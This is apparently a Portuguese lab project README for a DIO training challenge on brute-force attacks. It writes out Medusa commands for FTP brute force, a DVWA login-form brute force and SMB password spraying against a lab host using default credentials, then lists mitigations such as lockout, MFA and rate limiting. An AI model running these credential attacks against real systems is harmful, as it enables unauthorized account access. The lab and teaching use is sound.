Ataques de Força Bruta com Medusa e Medidas de Mitigação

Projeto prático desenvolvido para o desafio da DIO, com foco em compreender o funcionamento de ataques de força bruta, password spraying, criação de wordlists e medidas de prevenção em ambientes controlados (Kali Linux, Metasploitable 2 e DVWA).

Objetivos de Aprendizagem
Compreender ataques de força bruta em diferentes serviços (FTP, Web e SMB).
Entender a sintaxe e os módulos da ferramenta Medusa para auditoria de segurança.
Estruturar wordlists simples para testes controlados.
Propor medidas de mitigação para proteger serviços contra esse tipo de ataque.
Wordlists Utilizadas

As listas de exemplo utilizadas nos cenários estão na pasta /wordlists:

wordlists/users.txt: lista de usuários comuns (admin, root, msfadmin, user).
wordlists/passwords.txt: lista de senhas fracas/padrão (123456, admin, msfadmin, password).
Cenários de Ataque com Medusa
1. Força Bruta em FTP

Testa combinações de usuários e senhas contra o serviço FTP (porta 21):

bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp
2. Automação em Formulário Web (DVWA)

Testa tentativas de login em formulário web informando a página, os campos do formulário e a mensagem de erro:

bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form -m FORM:"/dvwa/login.php" -m FORM-DATA:"post&username=&password=&Login=Login" -m DENY-SIGNAL:"Login failed"
3. Password Spraying em SMB

Testa uma única senha comum (-p) contra vários usuários no serviço SMB (porta 445), reduzindo a chance de bloqueio de conta:

bash
medusa -h 192.168.56.101 -U wordlists/users.txt -p 123456 -M smbnt
Medidas de Mitigação
Bloqueio de conta (Account Lockout): bloquear temporariamente o acesso após um número limite de tentativas falhas.
Política de senhas fortes: proibir senhas padrão ou fracas e exigir comprimento mínimo com combinação de caracteres.
Autenticação Multifator (MFA): adicionar uma segunda camada de verificação além da senha.
Rate Limiting e CAPTCHA (Web): limitar requisições por IP e exigir verificação humana após falhas consecutivas.
Restrição de rede e protocolos seguros: limitar acesso a FTP/SMB via Firewall apenas para IPs autorizados e priorizar SFTP em vez de FTP.
